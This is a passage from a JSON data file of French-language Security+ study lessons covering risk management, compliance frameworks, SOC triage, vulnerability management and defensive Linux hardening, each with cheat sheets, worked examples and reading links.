          "La défense en profondeur empile les contrôles pour qu'un échec ne soit pas une compromission : si l'hameçonnage bat la formation, MFA et EDR se dressent encore en travers. « Supposer la compromission » conçoit la détection, la segmentation et le moindre privilège comme si les attaquants étaient déjà à l'intérieur — parce qu'éventuellement, ils y seront."
        ],
        "heading": "Confiance zéro et défense en couches"
      },
      {
        "body": [
          "Les contrôles physiques sont la couche la plus externe. Les bornes arrêtent les véhicules-béliers ; un sas — deux portes verrouillées entre elles, où la seconde ne s'ouvre qu'après la fermeture de la première — déjoue le talonnage ; une cage de Faraday bloque tous les signaux radio pour les salles où l'exfiltration sans-fil inquiète. Les câbles antivol dissuadent le vol opportuniste de portables, et les registres de visiteurs avec escortes rendent les non-employés responsables.",
          "La biométrie authentifie « quelque chose que vous êtes » : empreinte, iris, visage, voix. Deux taux d'erreur la gouvernent — le taux de fausse acceptation (admettre à tort) et le taux de faux rejet (refuser à tort) — et baisser l'un augmente l'autre. Le taux d'erreur croisé, où les deux sont égaux, permet de comparer les systèmes objectivement.",
          "Le piège de la biométrie est sa permanence : vous ne pouvez pas révoquer une empreinte compromise. Utilisez-la pour la commodité, et associez-la à quelque chose de révocable — un code PIN ou un jeton — quand les enjeux sont élevés."
        ],
        "heading": "Sécurité physique et biométrie"
      },
      {
        "body": [
          "La séparation des tâches divise les tâches critiques pour qu'aucune personne seule ne puisse accomplir une fraude — l'approbateur des paiements ne peut pas aussi les émettre. Le double contrôle va plus loin, exigeant deux personnes autorisées pour une action sensible, comme dans les cérémonies de clés et les gros transferts.",
          "La rotation des postes expose la fraude en mettant des yeux frais sur un rôle, et les congés obligatoires forcent une pause dans tout schéma qui exige une couverture constante — deux contrôles antifraude classiques, surtout en finance. Le « besoin d'en connaître » limite l'accès à l'information à ceux dont le rôle l'exige.",
          "Ces principes se composent : la classification étiquette les données, le besoin d'en connaître limite qui les voit, le moindre privilège limite ce qu'ils peuvent en faire, et la séparation des tâches garantit qu'aucune personne ne contrôle toute la chaîne."
        ],
        "heading": "Principes de conception qui préviennent la fraude"
      }
    ],
    "overview": [
      "Avant tout outil ou protocole, la sécurité repose sur une poignée d'idées qui reviennent à chaque examen et dans chaque vraie revue de conception : ce que vous protégez (la triade CIA), qui entre (AAA) et comment vous organisez la confiance (confiance zéro, défense en profondeur, moindre privilège).",
      "Cette leçon transforme ces abstractions en réflexes de travail — quel objectif une attaque par rançongiciel frappe, pourquoi un sas bat une pancarte polie, et comment les taux d'erreur biométriques s'arbitrent réellement."
    ]
  },
  "cy-risk": {
    "cheatSheet": [
      [
        "Qualitatif contre quantitatif",
        "Notes contre montants en dollars (ALE)"
      ],
      [
        "Matrice des risques",
        "Probabilité × impact"
      ],
      [
        "Inhérent contre résiduel",
        "Avant les contrôles contre après les contrôles"
      ],
      [
        "Appétit contre tolérance",
        "Combien accepté contre variation permise"
      ],
      [
        "Propriétaire du risque",
        "L'activité, pas la sécurité"
      ],
      [
        "ALE 50 k$ × 0,5 ARO",
        "25 k$ justifient des contrôles moins chers"
      ],
      [
        "Résultats de la BIA",
        "Fonctions critiques, RTO/RPO, dépendances"
      ],
      [
        "MTD",
        "Le RTO doit tenir dedans"
      ],
      [
        "BCP contre DRP",
        "Propriété affaires contre informatique ; DRP ⊂ BCP"
      ],
      [
        "Chaud / tiède / froid",
        "Prêt / heures / espace vide"
      ],
      [
        "Incrémentielle contre différentielle",
        "Depuis la dernière sauvegarde contre depuis la dernière complète"
      ],
      [
        "Échelle des tests",
        "Sur table → fonctionnel → interruption complète"
      ]
    ],
    "examples": [
      {
        "code": "ID du risque : R-014\nScénario :     Un rançongiciel chiffre les serveurs de fichiers via l'hameçonnage\nProbabilité :  Probable (4/5)\nImpact :       Majeur (4/5)          -> Risque inhérent 16 (Élevé)\nContrôles :    EDR, sauvegardes hors ligne, formation anti-hameçonnage\nRésiduel :     Possible (3) x Modéré (3) = 9 (Moyen)\nTraitement :   Atténuer ; responsable DSI ; revue trimestrielle",
        "explanation": "Le registre consigne le risque inhérent, les contrôles et le risque résiduel, avec un responsable. La direction décide ensuite si le résiduel tient dans l'appétit.",
        "title": "Entrée qualitative au registre des risques"
      }
    ],
    "further_reading": [
      {
        "title": "NIST SP 800-30 Rev. 1 : guide pour mener des évaluations des risques",
        "url": "https://csrc.nist.gov/pubs/sp/800/30/r1/final"
      },
      {
        "title": "NIST SP 800-37 Rev. 2 : référentiel de gestion des risques",
        "url": "https://csrc.nist.gov/pubs/sp/800/37/r2/final"
      },
      {
        "title": "Institut FAIR — analyse factorielle du risque d'information",
        "url": "https://www.fairinstitute.org/"
      }
    ],
    "learn": [
      {
        "body": [
          "Les évaluations qualitatives notent les risques élevé, moyen ou faible — rapide et peu coûteux. Les évaluations quantitatives y mettent des nombres : l'espérance de perte unique multipliée par le taux annualisé d'occurrence donne l'espérance de perte annualisée en dollars. Utilisez le qualitatif pour la vitesse, le quantitatif quand il faut justifier un budget.",
          "Une matrice des risques trace la probabilité contre l'impact, de sorte que le coin rouge — probabilité élevée fois impact élevé — exige une action en premier. Le risque inhérent est ce que vous affrontez avant les contrôles ; le risque résiduel est ce qui reste après. Le but n'est jamais un risque zéro ; c'est un risque résiduel égal ou inférieur à l'appétit fixé par la direction.",
          "Quatre réponses existent pour tout risque : l'atténuer avec des contrôles, le transférer avec une assurance ou l'externalisation, l'accepter avec une approbation formelle, ou l'éviter en arrêtant l'activité. L'acceptation est une décision documentée avec une date d'expiration, pas de la négligence — et le transfert ne supprime jamais votre responsabilité résiduelle."
        ],
        "heading": "Mesurer le risque et y répondre"
      },
      {
        "body": [
          "L'analyse d'impact sur l'activité identifie les fonctions critiques, fixe pour chacune les objectifs de délai et de point de reprise, et cartographie les dépendances dont elles ont besoin. Ses résultats — pas l'intuition de quiconque — pilotent le budget de continuité. La durée maximale d'interruption tolérée coiffe le tout : le RTO doit tenir dans le MTD, sinon la reprise n'est que du théâtre.",
          "Le plan de continuité d'activité garde toute l'organisation en marche et appartient à la direction d'affaires ; le plan de reprise après sinistre restaure les systèmes informatiques et appartient à l'informatique. Le DRP est un sous-ensemble du BCP. La planification de la relève nomme des remplaçants formés pour chaque rôle critique, parce que les incidents n'attendent pas le retour de l'unique expert.",
          "Appariez les sites alternatifs au RTO : les sites chauds tournent prêts pour une reprise en secondes à minutes, les sites tièdes exigent des heures, les sites froids sont un espace vide pour des reconstructions de plusieurs jours. Séparez géographiquement les sites principal et de reprise — un sinistre régional ne doit pas emporter les deux — et pensez aux réseaux électriques et aux plaines inondables, pas seulement au kilométrage."
        ],
        "heading": "Analyse d'impact et continuité"
      },
      {
        "body": [
          "Les sauvegardes complètes copient tout ; l'incrémentielle copie les changements depuis la dernière sauvegarde de tout type (rapide au quotidien, lente à restaurer) ; la différentielle copie les changements depuis la dernière complète (la voie médiane). Alignez la fréquence des sauvegardes sur l'objectif de point de reprise — une bande hebdomadaire ne peut pas servir un RPO de quatre heures.",
          "Testez le réalisme par étapes : les exercices sur table parlent d'un scénario, les exercices fonctionnels basculent réellement les systèmes, les tests d'interruption complète font tourner l'activité depuis le site alternatif. Montez graduellement, parce que les tests les plus réalistes risquent une vraie perturbation. Testez les générateurs en charge chaque mois — un générateur non testé est un espoir, pas un contrôle.",
          "La continuité vit ou meurt par la communication : qui contacte qui, par quels canaux hors bande, avec des messages pré-rédigés pour le personnel, les clients, les régulateurs et les médias. Répétez les arbres d'appels — les gens changent de numéro, et un exercice trouve les branches mortes avant 2 h du matin."
        ],
        "heading": "Sauvegardes, tests et communication"
      }
    ],
    "overview": [
      "La sécurité existe pour gérer le risque, pas pour l'éliminer — et le risque est un langage d'affaires, pas technique. Les dirigeants décident combien de risque accepter ; votre travail est de le mesurer honnêtement, de le chiffrer en dollars ou en notes claires, et de le ramener à la ligne qu'ils ont tracée.",
      "Cette leçon couvre la façon dont les risques sont évalués et traités, ce que produit une analyse d'impact sur l'activité, et comment la planification de la continuité garde l'organisation en vie quand les contrôles échouent."
    ]
  },
  "cy-governance": {
    "cheatSheet": [
      [
        "HIPAA",
        "PHI ; notification de compromission sous 60 jours"
      ],
      [
        "SOX 404",
        "Informatique contrôlée pour l'information financière"
      ],
      [
        "CCPA/CPRA",
        "Savoir, supprimer, refuser la vente"
      ],
      [
        "PCI DSS",
        "12 familles ; le volume fixe SAQ contre ROC"
      ],
      [
        "Droits RGPD",
        "Accès, rectification, effacement, portabilité, opposition"
      ],
      [
        "RMF du NIST",
        "Préparer→Catégoriser→Sélectionner→Mettre en œuvre→Évaluer→Autoriser→Surveiller"
      ],
      [
        "27001 contre 27002",
        "SMSI certifiable contre code de pratique"
      ],
      [
        "CIS IG1/2/3",
        "Hygiène de base → mature"
      ],
      [
        "Critères SOC 2",
        "Sécurité + D, IT, C, VP"
      ],
      [
        "Gouverner CSF 2.0",
        "Contexte, stratégie de risque, chaîne d'approvisionnement"
      ],
      [
        "Mots de passe 800-63B",
        "Longs, pas de rotation forcée, vérification des listes compromises"
      ],
      [
        "Audit interne contre externe",
        "Direction/continu contre régulateurs/ponctuel"
      ],
      [
        "Minimisation / limitation des finalités",
        "Seulement ce qu'il faut / seulement pourquoi collecté"
      ],
      [
        "Responsable contre sous-traitant",
        "Décide pourquoi contre agit sur instructions"
      ],
      [
        "Risque de quatrième partie",
        "Les fournisseurs de vos fournisseurs"
      ],
      [
        "Exigences d'un SLA",
        "Niveaux, mesure, remèdes"
      ]
    ],
    "examples": [
      {
        "code": "Politique        « Tout accès distant doit utiliser MFA. »        (obligatoire, haut niveau)\nNorme            « MFA doit être FIDO2 ou application d'authentification. »  (obligatoire, précis)\nProcédure        « 1. Ouvrir le portail  2. Enrôler la clé  3. Tester ... »  (étapes obligatoires)\nLigne directrice « Gardez une clé de secours en lieu sûr. »        (recommandé)",
        "explanation": "Les politiques énoncent l'intention et sont approuvées par la direction ; les normes et procédures les rendent mesurables ; les lignes directrices sont des conseils.",
        "title": "Politique, norme, procédure, ligne directrice"
      }
    ],
    "further_reading": [
      {
        "title": "Texte intégral du RGPD",
        "url": "https://gdpr-info.eu/"
      },
      {
        "title": "NIST SP 800-53 Rev. 5 : contrôles de sécurité et de vie privée",
        "url": "https://csrc.nist.gov/pubs/sp/800/53/r5/upd1/final"
      },
      {
        "title": "Normes PCI DSS",
        "url": "https://www.pcisecuritystandards.org/standards/pci-dss/"
      }
    ],
    "learn": [
      {
        "body": [
          "HIPAA protège les informations de santé détenues par les entités couvertes et leurs associés d'affaires, avec notification de compromission sous 60 jours. Sarbanes-Oxley exige une information financière fiable, ce qui force des systèmes informatiques contrôlés au titre de la section 404. La règle de sauvegarde GLBA exige des programmes de sécurité écrits dans les institutions financières — définies assez largement pour inclure les concessionnaires automobiles offrant du financement.",
          "La CCPA/CPRA de Californie accorde aux consommateurs les droits de savoir, de supprimer et de refuser la vente ou le partage de leurs données personnelles. FERPA protège les dossiers scolaires des étudiants. FISMA fait catégoriser, contrôler, évaluer, autoriser et surveiller en continu les systèmes fédéraux via le référentiel de gestion des risques du NIST.",
          "PCI DSS est une norme de l'industrie, pas une loi — mais ses douze familles d'exigences lient quiconque manipule des données de cartes, et le volume de transactions décide si vous vous auto-évaluez ou faites face à un rapport de conformité sur site. Le RGPD ajoute les droits des personnes concernées — accès, rectification, effacement, portabilité, opposition — et la directive ePrivacy superpose le consentement aux cookies."
        ],
        "heading": "Le paysage de la conformité"
      },
      {
        "body": [
          "Le référentiel de gestion des risques du NIST se déroule en sept étapes, l'autorisation étant une décision de risque explicite.",
          {
            "stack": {
              "items": [
                {
                  "badge": "1",
                  "does": "Fixer le contexte, les rôles et la stratégie de risque avant tout travail sur le système.",
                  "name": "Préparer"
                },
                {
                  "badge": "2",
                  "does": "Noter le système selon l'impact d'une perte de confidentialité, d'intégrité ou de disponibilité.",
                  "name": "Catégoriser"
                },
                {
                  "badge": "3",
                  "does": "Choisir une référence de contrôles et l'adapter.",
                  "name": "Sélectionner"
                },
                {
                  "badge": "4",
                  "does": "Mettre les contrôles en place et les documenter.",
                  "name": "Mettre en œuvre"
                },
                {
                  "badge": "5",
                  "does": "Tester que les contrôles fonctionnent comme prévu.",
                  "name": "Évaluer"
                },
                {
                  "badge": "6",
                  "does": "Un haut responsable accepte explicitement le risque résiduel.",
                  "name": "Autoriser"
                },
                {
                  "badge": "7",
                  "does": "Surveiller les contrôles et le risque en continu, et réévaluer en cas de changement.",
                  "name": "Surveiller"
                }
              ],
              "title": "Référentiel de gestion des risques du NIST (SP 800-37)"
            }
          },
          "ISO 27001 énonce les exigences certifiables d'un système de management de la sécurité de l'information ; ISO 27002 est le code de pratique compagnon, et ISO 27701 étend les deux à la vie privée.",
          "Les contrôles CIS v8 organisent dix-huit contrôles en groupes de mise en œuvre : IG1 est l'hygiène cyber de base que toute organisation devrait atteindre, IG2 et IG3 ajoutent de la profondeur pour les matures. SOC 2 rapporte sur cinq critères de services de confiance — Sécurité plus Disponibilité, Intégrité du traitement, Confidentialité et Vie privée au besoin — sous la norme d'audit SSAE 18.",
          "Le CSF 2.0 du NIST a ajouté Gouverner comme sixième fonction de haut niveau, plaçant le contexte organisationnel, la stratégie de risque et la surveillance de la chaîne d'approvisionnement au-dessus des cinq originales.",
          {
            "stack": {
              "items": [
                {
                  "badge": "GV",
                  "does": "Contexte organisationnel, stratégie de risque, politique et surveillance de la chaîne d'approvisionnement ; se situe au-dessus des cinq autres.",
                  "name": "Gouverner",
                  "tag": "Nouveau en 2.0"
                },
                {
                  "badge": "ID",
                  "does": "Comprendre les actifs, les risques et le contexte d'affaires.",
                  "name": "Identifier"
                },
                {
                  "badge": "PR",
                  "does": "Mesures qui limitent ou contiennent un incident.",
                  "name": "Protéger"
                },
                {
                  "badge": "DE",
                  "does": "Trouver rapidement les événements de cybersécurité.",
                  "name": "Détecter"
                },
                {
                  "badge": "RS",
                  "does": "Agir sur un incident détecté.",
                  "name": "Répondre"
                },
                {
                  "badge": "RC",
                  "does": "Restaurer les capacités et les services.",
                  "name": "Rétablir"
                }
              ],
              "title": "Fonctions du CSF 2.0 du NIST"
            }
          },
          "Pour le cloud, la matrice de contrôles cloud de la CSA cartographie les contrôles des fournisseurs vers ISO, SOC 2 et d'autres, et FedRAMP normalise l'autorisation pour l'usage cloud fédéral américain."
        ],
        "heading": "Les référentiels qui organisent la sécurité"
      },
      {
        "body": [
          "Ne collectez et ne conservez que ce dont vous avez besoin — la minimisation des données réduit à la fois le rayon d'impact d'une compromission et le fardeau de conformité — et ne l'utilisez qu'aux fins collectées, ce qui est la limitation des finalités. Connaissez vos régimes de données : les PII identifient une personne, les PHI sont des données de santé, les PCI sont des données de titulaires de cartes, chacune déclenchant des lois et des manipulations différentes.",
          "La souveraineté des données signifie que les données répondent aux lois du lieu où elles résident, pilotant les choix de résidence et de région cloud. Le droit à l'effacement est facile à promettre et difficile à livrer : chaque copie doit être trouvée dans les sauvegardes, journaux, analyses et systèmes des fournisseurs. La vraie anonymisation échappe au champ du RGPD ; la simple dé-identification, où la ré-identification reste possible, n'y échappe pas.",
          "Intégrez la vie privée dès le départ plutôt que de la greffer après. Le responsable du traitement décide des finalités et des moyens et porte la responsabilité première ; le sous-traitant n'agit que sur instructions. Déplacer des données personnelles au-delà des frontières exige une décision d'adéquation, des clauses contractuelles types ou des règles d'entreprise contraignantes — et un traitement à haut risque déclenche d'abord une analyse d'impact relative à la protection des données."
        ],
        "heading": "Principes de vie privée et droits sur les données"
      },
      {
        "body": [
          "Les politiques fixent l'intention : l'utilisation acceptable définit le comportement permis et les conséquences ; la rétention des données fixe combien de temps chaque type vit et comment il meurt ; le BYOD repose sur l'enrôlement MDM plus la conteneurisation ; et la politique IR autorise, le plan organise, le playbook exécute. NIST 800-63B a modernisé la pensée des mots de passe : phrases de passe longues, pas de rotation forcée sans cause, et vérifications contre les listes compromises.",
          "Les audits internes servent la direction et peuvent tourner en continu ; les audits externes servent les régulateurs ou les clients et sont ponctuels. Un bon périmètre énonce objectifs, systèmes, période et critères avant le travail de terrain. Les constatations signifient qu'un contrôle a échoué et exigent des réponses datées ; l'audit continu remplace l'échantillonnage annuel par des tests automatisés toujours actifs.",
          "Examinez les fournisseurs avant de signer — posture de sécurité, santé financière, preuves de conformité, historique d'incidents — parce que le levier s'évapore après la signature du contrat. Exigez des clauses de droit d'audit, définissez des SLA avec mesure et remèdes (pas des souhaits), et rappelez-vous le risque de quatrième partie : les fournisseurs de vos fournisseurs, que vous n'avez jamais examinés. Débarquez complètement — les comptes VPN orphelins de fournisseurs sont une voie de compromission classique."
        ],
        "heading": "Politiques, audits et risque tiers"
      }
    ],
    "overview": [
      "Quelqu'un doit décider ce que « suffisamment sûr » signifie, le prouver aux externes et garder les fournisseurs honnêtes. C'est la gouvernance : les lois qui vous contraignent, les référentiels qui vous organisent, les audits qui vous vérifient et les contrats qui lient vos tiers.",
      "Cette leçon cartographie le paysage de conformité que Security+ teste — HIPAA, SOX, PCI DSS, RGPD et compagnie — plus les référentiels, les principes de vie privée et les pratiques de risque fournisseur qui transforment la politique en preuve."
    ]
  },
  "secplus-soc-scenarios": {
    "cheatSheet": [
      [
        "Ordre de triage",
        "Contenir → enquêter → rétablir"
      ],
      [
        "Voyage impossible",
        "Deux endroits à la fois = compromission jusqu'à preuve du contraire"
      ],
      [
        "Bombardement push",
        "Beaucoup d'invites puis une approbation ; tuer la session"
      ],
      [
        "Corrélation",
        "Des signaux faibles se composent en indicateurs forts"
      ],
      [
        "Réglage des alertes",
        "Resserrer le périmètre, mesurer, jamais simplement supprimer"
      ],
      [
        "Chute silencieuse d'EPS",
        "Trou d'ingestion — une panne de détection"
      ],
      [
        "Niveaux de rétention",
        "Chaud 90 j / tiède mois / froid archive de conformité"
      ],
      [
        "Méthode de chasse",
        "Hypothèse + référence + enquête sur les écarts"
      ],
      [
        "Graduation SOAR",
        "Alerte seulement → humain dans la boucle → autonome"
      ],
      [
        "Bonne relève",
        "Chronologie, IoC, questions ouvertes, prochaines étapes"
      ],
      [
        "MTTD / MTTR",
        "Mesurer jusqu'à reprise complète, pas au confinement"
      ],
      [
        "NTP",
        "La synchronisation d'horloge est un contrôle de sécurité pour la corrélation"
      ]
    ],
    "examples": [
      {
        "code": "Scénario : des utilisateurs signalent des pop-ups ; l'EDR montre de nombreux hôtes\n           contactant un nouveau domaine toutes les 5 minutes.\n\nÉtape 1  Que se passe-t-il ?   Balisage -> C2 probable\nÉtape 2  Que demande-t-on ?    « MEILLEURE première action »\nÉtape 3  Éliminer :            tout réimager (trop tôt), ignorer (faux)\nÉtape 4  Réponse :             bloquer le domaine et isoler les hôtes touchés",
        "explanation": "Identifiez l'attaque, puis lisez exactement ce que la question demande : premier, meilleur ou plus probable. Le confinement vient habituellement avant l'éradication.",
        "title": "Travailler une question de scénario"
      }
    ],
    "further_reading": [
      {
        "title": "MITRE ATT&CK",
        "url": "https://attack.mitre.org/"
      },
      {
        "title": "Sigma — format de signature générique pour systèmes SIEM",
        "url": "https://github.com/SigmaHQ/sigma"
      },
      {
        "title": "SANS Internet Storm Center",
        "url": "https://isc.sans.edu/"
      }
    ],
    "learn": [
      {
        "body": [
          "Le triage répond à une question : est-ce malveillant, et est-ce encore actif ? Jusqu'à le savoir, la posture défendable est le confinement — désactiver le compte, isoler l'hôte, révoquer les sessions. L'enquête se poursuit ensuite sans que l'attaquant observe ou se propage. Chaque minute d'accès authentifié de l'attaquant est une perte de données potentielle.",
          "Le voyage impossible est de la physique, pas de la politique : un compte à deux endroits à la fois est compromis jusqu'à preuve du contraire, et aucune assurance d'un gestionnaire ne l'emporte. Le bombardement de notifications push, le mouvement latéral vers un contrôleur de domaine et le balisage partagent le même indice — un comportement de machine qu'aucune explication humaine ne justifie. Vérifiez après le confinement, jamais avant.",
          "La corrélation est la raison d'être des SIEM : un échec de connexion depuis un nouveau pays signifie peu seul, mais un échec suivi d'un succès depuis ce pays suivi d'un gros téléchargement est un motif. Entraînez-vous à lire des combinaisons, pas des alertes."
        ],
        "heading": "Triage : contenir d'abord, enquêter ensuite"
      },
      {
        "body": [
          "La fatigue des alertes est un échec de processus avec une correction technique : les règles bruyantes ont besoin de précision, pas de suppression. Resserrez le périmètre de la règle — exigez une connexion admin, excluez les sources connues bonnes, ajoutez de la corrélation — puis mesurez pendant deux semaines. Fermer en masse est un problème de culture que le réglage seul ne corrigera pas.",
          "Le pipeline de journaux est invisible jusqu'à ce qu'il casse : collecteurs et transmetteurs, analyse, normalisation, rétention chaude/tiède/froide. Une chute silencieuse d'EPS ou un flux non analysé après une mise à niveau de micrologiciel est une panne de détection — traitez-la comme telle, corrigez l'analyseur et réinjectez depuis les journaux bruts pour que le trou reste cherchable.",
          "Mesurez les résultats, pas le bruit : taux de vrais positifs, délai moyen de détection et de réponse jusqu'à reprise complète, et causes répétées. Le volume d'alertes mesure à quel point le SOC est bruyant ; MTTD/MTTR mesure à quel point il est bon."
        ],
        "heading": "Réglage, pipelines et métriques honnêtes"
      },
      {
        "body": [
          "La chasse aux menaces part d'une hypothèse et d'une référence : énumérez un mécanisme sur tout le parc et enquêtez sur les valeurs aberrantes. Compter en pile les tâches planifiées ou les abonnements WMI fonctionne parce que l'activité légitime se répète des milliers de fois — les attaquants se cachent dans les écarts rares.",
          "Les relèves de quart sont là où les enquêtes meurent. Une bonne relève documente la chronologie, les IoC, ce qui a été bloqué et, crucialement, ce qui n'a pas encore été vérifié — persistance, mouvement latéral — avec des prochaines étapes explicites. Les hypothèses non dites deviennent des suivis manqués.",
          "SOAR gagne sa place sur le travail à haut volume et faible jugement : triage d'hameçonnage, enrichissement, billetterie, blocage d'IoC. Les nouvelles automatisations passent d'alerte seulement à humain dans la boucle puis autonome selon le rayon d'impact — un faux positif dans un playbook d'isolation automatique est une panne que vous avez causée vous-même."
        ],
        "heading": "Chasse, relèves et couche humaine"
      }
    ],
    "overview": [
      "Les opérations de sécurité sont la discipline qui transforme des signaux en décisions sous pression. Chaque scénario de cette leçon est un jugement qu'un analyste affronte réellement : une alerte qui pourrait n'être rien ou tout, une règle bruyante que tout le monde a appris à ignorer, un utilisateur qui jure qu'il « naviguait juste ». Le bon geste est rarement le geste technique d'abord — c'est le geste opérationnel : contenir, vérifier, escalader, communiquer.",
      "Cette leçon couvre le triage et la corrélation SIEM, le réglage des alertes, les playbooks SOAR, les pipelines de journaux et la rétention, les hypothèses de chasse aux menaces, ainsi que les relèves et métriques qui gardent un SOC honnête. Si les decks de fondamentaux vous ont appris le vocabulaire, ces scénarios vous apprennent les réflexes."
    ]
  },
  "secplus-hardening-vuln": {
    "cheatSheet": [
      [
        "Priorisation",
        "Exposition + exploitabilité + valeur de l'actif, pas CVSS seul"
      ],
      [
        "Changement d'urgence",
        "Pour vulnérabilités de bord exploitées ; anneaux et retour arrière quand même"
      ],
      [
        "Systèmes non corrigeables",
        "Segmenter, liste blanche, surveiller, documenter l'exception"
      ],
      [
        "Dérive de référence",
        "Imposer en code ; alerter ; exceptions suivies et temporaires"
      ],
      [
        "Images dorées",
        "Reconstruire chaque mois en pipeline, analyser avant promotion"
      ],
      [
        "Exceptions",
        "Écrites, signées, mesure compensatoire, expiration"
      ],
      [
        "Découverte",
        "Analyses continues réconciliées avec la CMDB"
      ],
      [
        "Serveurs zombies",
        "Isoler → vérifier dépendances → effacer → retirer du domaine"
      ],
      [
        "Identifiants par défaut",
        "Prioriser par rayon d'impact ; runbook pour nouveaux appareils"
      ],
      [
        "SLA vulnérabilités",
        "Limités par le risque ; chaque constat a un propriétaire"
      ],
      [
        "Métriques conseil",
        "MTTR sur KEV/exposés, vieillissement des exceptions, répétitions"
      ],
      [
        "Buckets publics",
        "Blocage accès public par défaut + contrôle CI"
      ]
    ],
    "examples": [
      {
        "code": "apt update && apt upgrade -y                 # correctif\nsystemctl disable --now telnet.socket cups   # retirer les services inutiles\nsed -i 's/^#*PermitRootLogin.*/PermitRootLogin no/' /etc/ssh/sshd_config\nsed -i 's/^#*PasswordAuthentication.*/PasswordAuthentication no/' /etc/ssh/sshd_config\nufw default deny incoming && ufw allow 22/tcp && ufw enable\nsystemctl restart ssh",
        "explanation": "Corrigez, retirez ce qui ne sert pas, exigez des clés plutôt que des mots de passe et refusez par défaut au pare-feu. Les référentiels CIS donnent une checklist complète.",
        "title": "Durcir un nouveau serveur Linux"
      }
    ],
    "further_reading": [
      {
        "title": "Catalogue CISA des vulnérabilités exploitées connues",
        "url": "https://www.cisa.gov/known-exploited-vulnerabilities-catalog"
      },
      {
        "title": "Référentiels CIS",
        "url": "https://www.cisecurity.org/cis-benchmarks"
      },
      {
        "title": "NIST SP 800-40 Rev. 4 : guide de planification de la gestion des correctifs",
        "url": "https://csrc.nist.gov/pubs/sp/800/40/r4/final"
      }
    ],
    "learn": [
      {
        "body": [
          "CVSS mesure la vulnérabilité ; le risque la mesure dans votre environnement. Une RCE exposée à Internet avec exploit public prime sur un critique d'un hôte isolé sans exploit — exposition plus exploitabilité bat le chiffre. Les éléments du catalogue KEV et la proximité des joyaux de la couronne départagent.",
          "Le changement d'urgence existe exactement pour cela : une vulnérabilité de bord exploitée publiquement ne peut pas attendre le comité du vendredi. Mais les urgences exigent aussi de la discipline — anneaux par étapes, retour arrière testé, communication claire — ou le correctif devient sa propre panne.",
          "Les SLA doivent encoder le risque pour être réels : critiques exposés à Internet en jours, élevés internes en semaines, tout suivi avec propriétaires et dates. « Tout est critique » veut dire que rien ne l'est."
        ],
        "heading": "Prioriser par exposition, pas par gravité seule"
      },
      {
        "body": [
          "Une référence sécurisée est une configuration approuvée et verrouillée à laquelle chaque système est comparé — référentiels CIS ou STIG comme modèle, imposés en code. La dérive est l'ennemie constante : les changements « nécessaires pour dépanner » s'accumulent jusqu'à ce que le parc ne corresponde plus à la norme. Alertez sur la dérive et exigez des exceptions suivies et temporaires.",
          "Certains systèmes ne pourront jamais être corrigés : la machine XP qui pilote la presse, le thermostat du fournisseur en faillite, l'ERP en fin de vie. Le playbook est toujours le même — isoler sur un segment dédié, n'autoriser que le trafic nécessaire à la fonction, surveiller le segment, documenter l'exception de risque avec date de revue.",
          "Images dorées, garde-fous CI et réglages cloud en refus par défaut font de l'état sécurisé le défaut. Les mauvaises configurations répétées — le troisième bucket public, les mêmes 40 correctifs manquants sur chaque nouvelle VM — sont des échecs de garde-fous, pas de formation."
        ],
        "heading": "Références, dérive et non-corrigeables"
      },
      {
        "body": [
          "Les exceptions de vulnérabilité sont des acceptations de risque limitées dans le temps : écrites, signées au bon niveau d'autorité, avec mesures compensatoires et expiration. Quand la mesure compensatoire meurt ou que la revue expire, l'exception meurt avec elle. L'acceptation verbale s'évapore au premier incident.",
          "Les actifs inconnus sont des actifs non corrigés. La découverte doit être continue et réconciliée avec la CMDB, car les analyses ne voient que ce qu'on leur désigne. Les serveurs décommissionnés encore allumés et joints au domaine sont une infrastructure d'attaquant en attente — isolez, vérifiez les dépendances, puis effacez et retirez proprement.",
          "Répondez à « devenons-nous plus sûrs ? » par des résultats : délai moyen de remédiation des critiques exposés, vieillissement des exceptions, constats répétés. Les comptes de tickets fermés récompensent les constats faciles ; le conseil doit savoir à quelle vitesse les dangereux meurent."
        ],
        "heading": "Exceptions, actifs et mesure honnête"
      }
    ],
    "overview": [
      "Le durcissement et la gestion des vulnérabilités sont là où la sécurité rencontre le calendrier : chaque correctif rivalise avec la disponibilité, chaque référence avec la commodité, chaque exception avec la mémoire. Les scénarios de cette leçon sont les décisions qu'un ingénieur sécurité prend réellement — quel constat obtient la fenêtre d'urgence, que faire du système qu'on ne pourra jamais corriger, comment répondre à « devenons-nous plus sûrs ? »",
      "Cette leçon couvre la priorisation des correctifs par exposition et exploitabilité, les références sécurisées et la dérive, la découverte d'actifs, les mesures compensatoires pour systèmes non corrigeables, la discipline des exceptions et les métriques qui prouvent qu'un programme de vulnérabilités fonctionne."
    ]
  },
  "secplus-secops-tooling": {
    "cheatSheet": [
      [
        "Altération EDR + journaux effacés",
        "Isoler — technique, pas un bug"
      ],
      [
        "LOLBins",
        "Juger parent-enfant + emplacement + sortie, pas le binaire"
      ],
      [
        "Boucle quarantaine NAC",
        "Vérifier le décalage de télémétrie avant de contourner"
      ],
      [
        "Wi-Fi invité",
        "Isoler complètement ; l'inscription est secondaire"
      ],
      [
        "Réglage DLP",
        "Exceptions étroites avec approbation, jamais désactivation globale"
      ],
      [
        "JML",
        "Le système RH de référence pilote provisionnement/déprovisionnement"
      ],
      [
        "Comptes orphelins",
        "Premier vecteur interne ; corriger le flux, pas que les comptes"
      ],
      [
        "PAM",
        "Coffre, rotation, JIT, session enregistrée"
      ],
      [
        "Break-glass",
        "Double contrôle, journalisé, rotation obligatoire ensuite"
      ],
      [
        "Ordre SOAR",
        "Alerte seule → humain dans la boucle → autonome"
      ],
      [
        "Fédération",
        "Une identité, une politique MFA, un interrupteur d'arrêt"
      ],
      [
        "Contrôle USB",
        "GPO/MDM appliquée + surveillance + exceptions approuvées"
      ]
    ],
    "examples": [
      {
        "code": "Question                                    Outil\n------------------------------------------  ---------------------\nQuels ports sont ouverts sur cet hôte ?     nmap -sV 10.0.0.5\nQu'est-ce qui traverse le câble ?           tcpdump / Wireshark\nQuelles CVE connues touchent ces hôtes ?    Scanner de vulnérabilités\nQue s'est-il passé partout à 2 h ?          Recherche SIEM\nCe fichier est-il malveillant ?             Bac à sable / empreinte",
        "explanation": "Les scénarios d'examen décrivent souvent la question et attendent le nom de l'outil. Associez le besoin à la source de données.",
        "title": "Quel outil répond à quelle question ?"
      }
    ],
    "further_reading": [
      {
        "title": "Documentation Microsoft Defender for Endpoint",
        "url": "https://learn.microsoft.com/en-us/defender-endpoint/"
      },
      {
        "title": "MITRE ATT&CK — techniques d'entreprise",
        "url": "https://attack.mitre.org/techniques/enterprise/"
      },
      {
